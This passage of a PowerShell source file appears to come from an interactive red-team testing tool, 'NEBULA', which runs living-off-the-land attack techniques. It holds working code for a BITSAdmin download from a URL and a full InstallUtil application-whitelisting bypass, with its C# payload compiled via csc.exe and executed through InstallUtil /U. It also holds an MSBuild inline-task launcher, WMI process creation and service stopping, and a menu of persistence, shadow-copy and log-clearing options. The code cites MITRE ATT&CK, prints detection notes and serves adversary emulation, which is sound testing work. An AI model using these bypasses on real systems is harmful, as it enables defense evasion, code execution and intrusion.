        $result = bitsadmin /addfile $jobName $url $outputFile
        Write-Host "  [*] Added file to job" -ForegroundColor Gray
        
        # Resume job
        $result = bitsadmin /resume $jobName
        Write-Host "  [*] Resumed job (downloading...)" -ForegroundColor Gray
        
        # Wait a bit
        Start-Sleep -Seconds 3
        
        # Complete job
        $result = bitsadmin /complete $jobName
        Write-Host "  [*] Completed job" -ForegroundColor Gray
        
        if (Test-Path $outputFile) {
            Write-Host ""
            Write-Host "  [+] SUCCESS! File downloaded via BITS" -ForegroundColor Green
            Write-Host "  [*] Location: $outputFile" -ForegroundColor Cyan
            Write-Host "  [*] Size: $((Get-Item $outputFile).Length) bytes" -ForegroundColor Gray
            Log-TestResult -TestName "BITSAdmin Transfer" -Status "SUCCESS" -Details "Job: $jobName, URL: $url" -Technique "LOLBAS - BITSAdmin"
        } else {
            Write-Host ""
            Write-Host "  [-] FAILED: File not downloaded" -ForegroundColor Red
            Log-TestResult -TestName "BITSAdmin Transfer" -Status "FAILED" -Details "File not found" -Technique "LOLBAS - BITSAdmin"
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "BITSAdmin Transfer" -Status "ERROR" -Details $_.Exception.Message -Technique "LOLBAS - BITSAdmin"
        
        # Try to clean up
        try { bitsadmin /cancel $jobName 2>&1 | Out-Null } catch {}
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-InstallUtil {
    Write-Host ""
    Write-Host "  [!] InstallUtil AppLocker Bypass (Atomic Red Team T1218.004)" -ForegroundColor Yellow
    Write-Host "  [*] This will compile and execute a .NET assembly via InstallUtil" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Options:" -ForegroundColor Cyan
    Write-Host "    1. Execute InstallUtil bypass (compile + run)" -ForegroundColor Gray
    Write-Host "    2. View reference/technique info" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-2): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    if ($option -eq "2") {
        $refPath = Join-Path $PSScriptRoot "examples\installutil_bypass.txt"
        Write-Host ""
        Write-Host "  [*] InstallUtil Bypass Technique:" -ForegroundColor Yellow
        Write-Host ""
        Write-Host "  InstallUtil.exe is a .NET utility that can execute installer" -ForegroundColor Gray
        Write-Host "  components in assemblies. Attackers abuse the Uninstall() method" -ForegroundColor Gray
        Write-Host "  to execute arbitrary code and bypass application whitelisting." -ForegroundColor Gray
        Write-Host ""
        Write-Host "  MITRE ATT&CK: T1218.004" -ForegroundColor Cyan
        Write-Host ""
        if (Test-Path $refPath) {
            Get-Content $refPath | ForEach-Object { Write-Host "  $_" -ForegroundColor DarkGray }
        }
        Write-Host ""
        Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
        $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
        return
    }
    
    if ($option -ne "1") {
        Write-Host "  [-] Invalid option" -ForegroundColor Red
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [!] This will:" -ForegroundColor Yellow
    Write-Host "      1. Create a C# source file with installer code" -ForegroundColor Gray
    Write-Host "      2. Compile it using csc.exe" -ForegroundColor Gray
    Write-Host "      3. Execute via InstallUtil.exe /U (Uninstall method)" -ForegroundColor Gray
    Write-Host "      4. Launch calc.exe to demonstrate code execution" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled." -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Starting InstallUtil bypass..." -ForegroundColor Yellow
    
    # Paths
    $framework = "C:\Windows\Microsoft.NET\Framework\v4.0.30319"
    $framework64 = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319"
    $cscPath = ""
    $installUtilPath = ""
    
    # Find csc.exe and InstallUtil.exe
    if (Test-Path "$framework64\csc.exe") {
        $cscPath = "$framework64\csc.exe"
        $installUtilPath = "$framework64\InstallUtil.exe"
    } elseif (Test-Path "$framework\csc.exe") {
        $cscPath = "$framework\csc.exe"
        $installUtilPath = "$framework\InstallUtil.exe"
    } else {
        Write-Host "  [-] ERROR: csc.exe not found. .NET Framework required." -ForegroundColor Red
        Log-TestResult -TestName "InstallUtil Bypass" -Status "FAILED" -Details "csc.exe not found" -Technique "LOLBAS - InstallUtil"
        Write-Host ""
        Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
        $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
        return
    }
    
    Write-Host "  [+] Found csc.exe: $cscPath" -ForegroundColor Green
    Write-Host "  [+] Found InstallUtil.exe: $installUtilPath" -ForegroundColor Green
    
    # Create temp paths
    $tempDir = $env:TEMP
    $csFile = Join-Path $tempDir "NEBULA_InstallUtil_T1218004.cs"
    $dllFile = Join-Path $tempDir "NEBULA_InstallUtil_T1218004.dll"
    
    # C# source code - Atomic Red Team style
    $sourceCode = @'
using System;
using System.ComponentModel;
using System.Configuration.Install;
using System.Diagnostics;

namespace InstallUtilBypass
{
    [RunInstaller(true)]
    public class AtomicInstaller : Installer
    {
        public override void Install(System.Collections.IDictionary stateSaver)
        {
            base.Install(stateSaver);
        }

        public override void Uninstall(System.Collections.IDictionary savedState)
        {
            base.Uninstall(savedState);
            Process.Start("calc.exe");
            Console.WriteLine("[+] NEBULA InstallUtil Bypass - Code Executed!");
        }
    }
}
'@
    
    try {
        # Step 1: Write C# source
        Write-Host ""
        Write-Host "  [*] Step 1: Creating C# source file..." -ForegroundColor Yellow
        $sourceCode | Out-File -FilePath $csFile -Encoding ASCII -Force
        Write-Host "  [+] Created: $csFile" -ForegroundColor Green
        
        # Step 2: Compile with csc.exe
        Write-Host ""
        Write-Host "  [*] Step 2: Compiling with csc.exe..." -ForegroundColor Yellow
        Write-Host "  [*] Command: csc.exe /target:library /out:$dllFile $csFile" -ForegroundColor Gray
        
        $compileArgs = "/target:library", "/out:$dllFile", $csFile
        $compileResult = & $cscPath $compileArgs 2>&1
        
        if (Test-Path $dllFile) {
            Write-Host "  [+] Compiled: $dllFile" -ForegroundColor Green
        } else {
            Write-Host "  [-] Compilation failed:" -ForegroundColor Red
            $compileResult | ForEach-Object { Write-Host "      $_" -ForegroundColor Red }
            Log-TestResult -TestName "InstallUtil Bypass" -Status "FAILED" -Details "Compilation failed" -Technique "LOLBAS - InstallUtil"
            
            # Cleanup
            if (Test-Path $csFile) { Remove-Item $csFile -Force }
            
            Write-Host ""
            Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
            $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
            return
        }
        
        # Step 3: Execute via InstallUtil /U
        Write-Host ""
        Write-Host "  [*] Step 3: Executing via InstallUtil.exe /U..." -ForegroundColor Yellow
        Write-Host "  [*] Command: InstallUtil.exe /logfile= /LogToConsole=false /U $dllFile" -ForegroundColor Gray
        Write-Host ""
        
        $installUtilArgs = "/logfile=", "/LogToConsole=false", "/U", $dllFile
        $execResult = & $installUtilPath $installUtilArgs 2>&1
        
        Write-Host "  [+] SUCCESS! InstallUtil bypass executed" -ForegroundColor Green
        Write-Host "  [*] Calc.exe should have launched" -ForegroundColor Cyan
        Write-Host ""
        Write-Host "  [*] Detection notes:" -ForegroundColor Yellow
        Write-Host "      - Parent process: InstallUtil.exe" -ForegroundColor Gray
        Write-Host "      - Child process: calc.exe" -ForegroundColor Gray
        Write-Host "      - Look for InstallUtil.exe loading unusual DLLs" -ForegroundColor Gray
        
        Log-TestResult -TestName "InstallUtil Bypass" -Status "SUCCESS" -Details "Compiled and executed via InstallUtil /U" -Technique "LOLBAS - InstallUtil"
        
        # Cleanup
        Write-Host ""
        Write-Host "  [*] Cleaning up temp files..." -ForegroundColor Gray
        if (Test-Path $csFile) { Remove-Item $csFile -Force }
        if (Test-Path $dllFile) { Remove-Item $dllFile -Force }
        # InstallUtil creates these files
        $installLog = Join-Path $tempDir "NEBULA_InstallUtil_T1218004.InstallLog"
        if (Test-Path $installLog) { Remove-Item $installLog -Force }
        Write-Host "  [+] Cleanup complete" -ForegroundColor Green
        
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "InstallUtil Bypass" -Status "ERROR" -Details $_.Exception.Message -Technique "LOLBAS - InstallUtil"
        
        # Cleanup on error
        if (Test-Path $csFile) { Remove-Item $csFile -Force -ErrorAction SilentlyContinue }
        if (Test-Path $dllFile) { Remove-Item $dllFile -Force -ErrorAction SilentlyContinue }
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-MSBuild {
    Write-Host ""
    Write-Host "  [!] MSBuild Inline Task Execution" -ForegroundColor Yellow
    Write-Host "  [*] MSBuild can execute C# code embedded in project files." -ForegroundColor Cyan
    Write-Host ""
    
    $csproPath = Join-Path $PSScriptRoot "examples\msbuild_inline_task.csproj"
    
    if (Test-Path $csproPath) {
        Write-Host "  [*] Atomic Red Team payload found: msbuild_inline_task.csproj" -ForegroundColor Green
        Write-Host ""
        Write-Host "  Execute MSBuild with Atomic Red Team payload? (Y/N): " -NoNewline -ForegroundColor Yellow
        $confirm = Read-Host
        
        if ($confirm -eq "Y") {
            $msbuildPath = "C:\Windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe"
            if (Test-Path $msbuildPath) {
                Write-Host ""
                Write-Host "  [*] Executing MSBuild..." -ForegroundColor Yellow
                Write-Host "  [*] Command: $msbuildPath `"$csproPath`"" -ForegroundColor Gray
                Write-Host ""
                
                try {
                    $output = & $msbuildPath "$csproPath" 2>&1
                    Write-Host "  [+] SUCCESS! MSBuild executed" -ForegroundColor Green
                    Write-Host ""
                    Write-Host "  Output:" -ForegroundColor Cyan
                    $output | ForEach-Object { Write-Host "    $_" -ForegroundColor DarkGray }
                    Log-TestResult -TestName "MSBuild Execution" -Status "SUCCESS" -Details "File: $csproPath" -Technique "LOLBAS - MSBuild"
                } catch {
                    Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
                    Log-TestResult -TestName "MSBuild Execution" -Status "ERROR" -Details $_.Exception.Message -Technique "LOLBAS - MSBuild"
                }
            } else {
                Write-Host "  [-] MSBuild.exe not found at: $msbuildPath" -ForegroundColor Red
                Write-Host "  [*] Try: C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" -ForegroundColor Yellow
                Log-TestResult -TestName "MSBuild Execution" -Status "FAILED" -Details "MSBuild not found" -Technique "LOLBAS - MSBuild"
            }
        } else {
            Write-Host "  [-] Cancelled." -ForegroundColor Gray
        }
    } else {
        Write-Host "  [-] Atomic Red Team payload not found at: $csproPath" -ForegroundColor Red
        Write-Host ""
        Write-Host "  Example Command:" -ForegroundColor Cyan
        Write-Host "  C:\Windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe payload.csproj" -ForegroundColor DarkGray
        Log-TestResult -TestName "MSBuild Execution" -Status "INFO" -Details "Payload not found" -Technique "LOLBAS - MSBuild"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

# ============================================================================
# ADVANCED WMI
# ============================================================================

function Show-Win32ProcessMethods {
    Write-Host ""
    Write-Host "  [*] Win32_Process Methods:" -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $class = [wmiclass]"Win32_Process"
        $methods = $class.Methods
        
        foreach ($method in $methods) {
            Write-Host "  ► " -NoNewline -ForegroundColor Cyan
            Write-Host $method.Name -ForegroundColor White
            
            if ($method.InParameters) {
                foreach ($param in $method.InParameters.Properties) {
                    Write-Host "      In: $($param.Name) ($($param.CimType))" -ForegroundColor Gray
                }
            }
            
            if ($method.OutParameters) {
                foreach ($param in $method.OutParameters.Properties) {
                    Write-Host "      Out: $($param.Name) ($($param.CimType))" -ForegroundColor DarkGray
                }
            }
            Write-Host ""
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Show-Win32ServiceMethods {
    Write-Host ""
    Write-Host "  [*] Win32_Service Methods:" -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $class = [wmiclass]"Win32_Service"
        $methods = $class.Methods
        
        foreach ($method in $methods) {
            Write-Host "  ► " -NoNewline -ForegroundColor Cyan
            Write-Host $method.Name -ForegroundColor White
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Search-WMIClasses {
    Write-Host ""
    Write-Host "  Enter search term: " -NoNewline -ForegroundColor Yellow
    $search = Read-Host
    
    if ([string]::IsNullOrWhiteSpace($search)) {
        Write-Host "  [-] No search term provided." -ForegroundColor Red
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Searching for WMI classes matching '$search'..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $classes = Get-WmiObject -List | Where-Object { $_.Name -match $search }
        
        Write-Host "  [+] Found $($classes.Count) matching classes:" -ForegroundColor Green
        Write-Host ""
        
        foreach ($class in $classes | Select-Object -First 20) {
            Write-Host "  ► " -NoNewline -ForegroundColor Cyan
            Write-Host $class.Name -ForegroundColor White
        }
        
        if ($classes.Count -gt 20) {
            Write-Host ""
            Write-Host "  [*] ... and $($classes.Count - 20) more" -ForegroundColor Gray
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Show-WMINamespaces {
    Write-Host ""
    Write-Host "  [*] Enumerating WMI Namespaces..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        function Get-WmiNamespace {
            param([string]$namespace = "root")
            
            Get-WmiObject -Namespace $namespace -Class __NAMESPACE | ForEach-Object {
                $fullPath = "$namespace\$($_.Name)"
                Write-Host "  ► " -NoNewline -ForegroundColor Cyan
                Write-Host $fullPath -ForegroundColor White
                
                try {
                    Get-WmiNamespace -namespace $fullPath
                } catch {}
            }
        }
        
        Get-WmiNamespace -namespace "root"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-CustomWMIMethod {
    Write-Host ""
    Write-Host "  [*] Custom WMI Method Invocation" -ForegroundColor Yellow
    Write-Host ""
    Write-Host "  Quick Options:" -ForegroundColor Cyan
    Write-Host "    1. Win32_Process.Create (calc.exe)" -ForegroundColor Gray
    Write-Host "    2. Win32_Service.StopService (pick a service)" -ForegroundColor Gray
    Write-Host "    3. Custom class/method" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-3): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    $className = ""
    $methodName = ""
    $args = $null
    
    switch ($option) {
        "1" {
            Write-Host ""
            Write-Host "  [*] Will execute: Win32_Process.Create('calc.exe')" -ForegroundColor Cyan
            Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
            $confirm = Read-Host
            
            if ($confirm -ne "Y") {
                Write-Host "  [-] Cancelled." -ForegroundColor Gray
                Start-Sleep -Seconds 1
                return
            }
            
            try {
                $result = Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "calc.exe"
                if ($result.ReturnValue -eq 0) {
                    Write-Host "  [+] SUCCESS! PID: $($result.ProcessId)" -ForegroundColor Green
                    Log-TestResult -TestName "Custom WMI Method" -Status "SUCCESS" -Details "Win32_Process.Create, PID: $($result.ProcessId)" -Technique "WMI Method Invocation"
                } else {
                    Write-Host "  [-] FAILED with code: $($result.ReturnValue)" -ForegroundColor Red
                    Log-TestResult -TestName "Custom WMI Method" -Status "FAILED" -Details "Return code: $($result.ReturnValue)" -Technique "WMI Method Invocation"
                }
            } catch {
                Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
                Log-TestResult -TestName "Custom WMI Method" -Status "ERROR" -Details $_.Exception.Message -Technique "WMI Method Invocation"
            }
        }
        "2" {
            Write-Host ""
            Write-Host "  Enter service name (e.g., 'Spooler'): " -NoNewline -ForegroundColor Yellow
            $serviceName = Read-Host
            
            if ([string]::IsNullOrWhiteSpace($serviceName)) {
                Write-Host "  [-] No service name provided" -ForegroundColor Red
                Start-Sleep -Seconds 1
                return
            }
            
            Write-Host ""
            Write-Host "  [!] This will STOP the service: $serviceName" -ForegroundColor Red
            Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
            $confirm = Read-Host
            
            if ($confirm -ne "Y") {
                Write-Host "  [-] Cancelled." -ForegroundColor Gray
                Start-Sleep -Seconds 1
                return
            }
            
            try {
                $service = Get-WmiObject -Class Win32_Service -Filter "Name='$serviceName'"
                if ($service) {
                    $result = $service.StopService()
                    if ($result.ReturnValue -eq 0) {
                        Write-Host "  [+] SUCCESS! Service stopped" -ForegroundColor Green
                        Log-TestResult -TestName "Custom WMI Method" -Status "SUCCESS" -Details "Win32_Service.StopService: $serviceName" -Technique "WMI Method Invocation"
                    } else {
                        Write-Host "  [-] FAILED with code: $($result.ReturnValue)" -ForegroundColor Red
                        Log-TestResult -TestName "Custom WMI Method" -Status "FAILED" -Details "Return code: $($result.ReturnValue)" -Technique "WMI Method Invocation"
                    }
                } else {
                    Write-Host "  [-] Service not found: $serviceName" -ForegroundColor Red
                    Log-TestResult -TestName "Custom WMI Method" -Status "FAILED" -Details "Service not found" -Technique "WMI Method Invocation"
                }
            } catch {
                Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
                Log-TestResult -TestName "Custom WMI Method" -Status "ERROR" -Details $_.Exception.Message -Technique "WMI Method Invocation"
            }
        }
        "3" {
            Write-Host ""
            Write-Host "  Enter WMI Class Name: " -NoNewline -ForegroundColor Yellow
            $className = Read-Host
            
            if ([string]::IsNullOrWhiteSpace($className)) {
                Write-Host "  [-] No class name provided" -ForegroundColor Red
                Start-Sleep -Seconds 1
                return
            }
            
            Write-Host "  Enter Method Name: " -NoNewline -ForegroundColor Yellow
            $methodName = Read-Host
            
            if ([string]::IsNullOrWhiteSpace($methodName)) {
                Write-Host "  [-] No method name provided" -ForegroundColor Red
                Start-Sleep -Seconds 1
                return
            }
            
            Write-Host ""
            Write-Host "  [!] Invoking: $className.$methodName()" -ForegroundColor Yellow
            Write-Host "  [!] No arguments will be passed" -ForegroundColor Magenta
            Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
            $confirm = Read-Host
            
            if ($confirm -ne "Y") {
                Write-Host "  [-] Cancelled." -ForegroundColor Gray
                Start-Sleep -Seconds 1
                return
            }
            
            try {
                $result = Invoke-WmiMethod -Class $className -Name $methodName
                Write-Host "  [+] Method invoked" -ForegroundColor Green
                Write-Host "  [*] Return Value: $($result.ReturnValue)" -ForegroundColor Cyan
                Log-TestResult -TestName "Custom WMI Method" -Status "SUCCESS" -Details "$className.$methodName" -Technique "WMI Method Invocation"
            } catch {
                Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
                Log-TestResult -TestName "Custom WMI Method" -Status "ERROR" -Details $_.Exception.Message -Technique "WMI Method Invocation"
            }
        }
        default {
            Write-Host "  [-] Invalid option" -ForegroundColor Red
            Start-Sleep -Seconds 1
            return
        }
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

# ============================================================================
# MAIN PROGRAM LOOP
# ============================================================================

function Start-Nebula {
    $running = $true
    
    while ($running) {
        Show-MainMenu
        Write-Host "  Select option: " -NoNewline -ForegroundColor Yellow
        $choice = Read-Host
        
        switch ($choice.ToUpper()) {
            "1" {
                $subRunning = $true
                while ($subRunning) {
                    Show-WMIMenu
                    Write-Host "  Select option: " -NoNewline -ForegroundColor Yellow
                    $subChoice = Read-Host
                    
                    switch ($subChoice.ToUpper()) {
                        "1" { Invoke-WMICalc }
                        "2" { Invoke-WMICustomCommand }
                        "3" { Invoke-WMIMSIExec }
                        "4" { 
                            Write-Host ""
                            Write-Host "  [*] Win32_ProcessStartTrace is an event class for monitoring." -ForegroundColor Cyan
                            Write-Host "  [*] Use with WMI event subscriptions." -ForegroundColor Cyan
                            Write-Host ""
                            Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
                            $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
                        }
                        "5" { Show-ProcessWMIClasses }
                        "6" { Invoke-WMIProduct }
                        "7" { Invoke-WMIService }
                        "8" { Invoke-WMIShadowCopy }
                        "9" { Invoke-WMIReboot }
                        "10" { Invoke-WMIRegistry }
                        "11" { Invoke-WMIClearLogs }
                        "12" { Invoke-WMIActiveScript }
                        "13" { Invoke-CustomWMIQuery }
                        "B" { $subRunning = $false }
                        default { 
                            Write-Host "  [-] Invalid option" -ForegroundColor Red
                            Start-Sleep -Seconds 1
                        }
                    }
                }
            }
            "2" {
                $subRunning = $true
                while ($subRunning) {
                    Show-COMMenu
                    Write-Host "  Select option: " -NoNewline -ForegroundColor Yellow
                    $subChoice = Read-Host
                    
                    switch ($subChoice.ToUpper()) {
                        "1" { Invoke-COMWScriptShell }
                        "2" { Invoke-COMShellApplication }
                        "3" { Invoke-COMWScriptNetwork }
                        "4" { Invoke-COMOutlook }
                        "5" { Invoke-COMExcel }
                        "6" { Invoke-COMScheduleService }
                        "7" { Invoke-COMMMC20 }
                        "8" { Invoke-COMShellWindows }
                        "9" { Invoke-COMHtmlFile }
                        "10" { Invoke-COMWbemScripting }
                        "11" { Invoke-COMWinMgmt }
                        "12" { Invoke-COMBitLockerMove }
                        "13" { Show-ExecutableCOMObjects }
                        "B" { $subRunning = $false }
                        default { 
                            Write-Host "  [-] Invalid option" -ForegroundColor Red
                            Start-Sleep -Seconds 1
                        }
                    }
                }
            }
            "3" {
                $subRunning = $true
                while ($subRunning) {
                    Show-PersistenceMenu
                    Write-Host "  Select option: " -NoNewline -ForegroundColor Yellow
                    $subChoice = Read-Host
                    
                    switch ($subChoice.ToUpper()) {
                        "1" { Invoke-WMIEventSubscription }
                        "2" { Invoke-ScheduledTaskCOM }
                        "3" { Invoke-RegistryRunKey }
                        "4" { Invoke-StartupFolder }
                        "5" { Show-WMIFilterConsumer }
                        "6" { Test-COMHijacking }
                        "B" { $subRunning = $false }
                        default { 
                            Write-Host "  [-] Invalid option" -ForegroundColor Red
                            Start-Sleep -Seconds 1
                        }
                    }
                }
            }
            "4" {
                $subRunning = $true
                while ($subRunning) {
                    Show-LOLBASMenu
                    Write-Host "  Select option: " -NoNewline -ForegroundColor Yellow
                    $subChoice = Read-Host
                    
                    switch ($subChoice.ToUpper()) {
                        "1" { Invoke-RegSvr32Squiblydoo }
                        "2" { Invoke-MSHTA }
                        "3" { Invoke-Rundll32JS }
                        "4" { Invoke-CertUtil }
                        "5" { Invoke-BITSAdmin }
                        "6" { Invoke-InstallUtil }
                        "7" { Invoke-MSBuild }
                        "B" { $subRunning = $false }
                        default { 
                            Write-Host "  [-] Invalid option" -ForegroundColor Red
                            Start-Sleep -Seconds 1
                        }
                    }
                }
            }
            "5" {
                $subRunning = $true
                while ($subRunning) {
                    Show-AdvancedWMIMenu
                    Write-Host "  Select option: " -NoNewline -ForegroundColor Yellow
                    $subChoice = Read-Host
                    
                    switch ($subChoice.ToUpper()) {
                        "1" { Show-Win32ProcessMethods }
                        "2" { Show-Win32ServiceMethods }
                        "3" { Search-WMIClasses }
                        "4" { Show-WMINamespaces }
                        "5" { Invoke-CustomWMIMethod }
                        "B" { $subRunning = $false }
                        default { 
                            Write-Host "  [-] Invalid option" -ForegroundColor Red
                            Start-Sleep -Seconds 1
                        }
                    }
                }
            }
            "6" { Show-TestResults }
            "7" { Clear-TestResults }
            "8" { Export-TestResultsMenu }
            "Q" { 
                $running = $false
                Show-Banner
                Write-Host "  [*] Thank you for using NEBULA!" -ForegroundColor Cyan
                Write-Host "  [*] Total tests run: $($Script:TestResults.Count)" -ForegroundColor Cyan
                Write-Host ""
            }
            default { 
                Write-Host "  [-] Invalid option" -ForegroundColor Red
                Start-Sleep -Seconds 1
            }
        }
    }
}

Start-Nebula